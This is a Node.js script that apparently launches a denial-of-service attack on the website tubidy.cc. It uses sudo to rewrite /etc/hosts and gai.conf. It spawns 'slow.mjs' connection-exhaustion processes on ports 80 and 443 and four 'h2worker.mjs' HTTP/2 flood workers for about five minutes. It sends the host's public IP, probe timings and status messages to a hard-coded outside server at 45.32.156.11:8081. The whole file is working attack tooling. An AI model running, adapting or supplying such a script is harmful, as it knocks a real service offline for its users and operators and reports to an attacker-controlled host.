import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('sudo apt-get update -qq && sudo apt-get install -y -qq curl');
sh("echo 'precedence ::ffff:0:0/96 100' | sudo tee -a /etc/gai.conf >/dev/null");
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const curlh = sh("curl -sk -m 6 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
report('DIAG5 ip=' + ip + ' direct=' + direct + ' curlh=' + curlh + ' node=' + sh('node -v'));
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; exec node slow.mjs ' + p + ' 12000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
const workers = [];
for (let i = 0; i < 4; i++) { const w = spawn('node', ['h2worker.mjs', '320', '12', '100'], { stdio: 'ignore' }); workers.push(w); }
report('NODEH2 started 4 workers');
const end = Date.now() + 320000;
while (Date.now() < end) { await new Promise(r => setTimeout(r, 15000)); }
for (const w of workers) { try { w.kill('SIGTERM'); } catch (e) {} }
report('DONE');
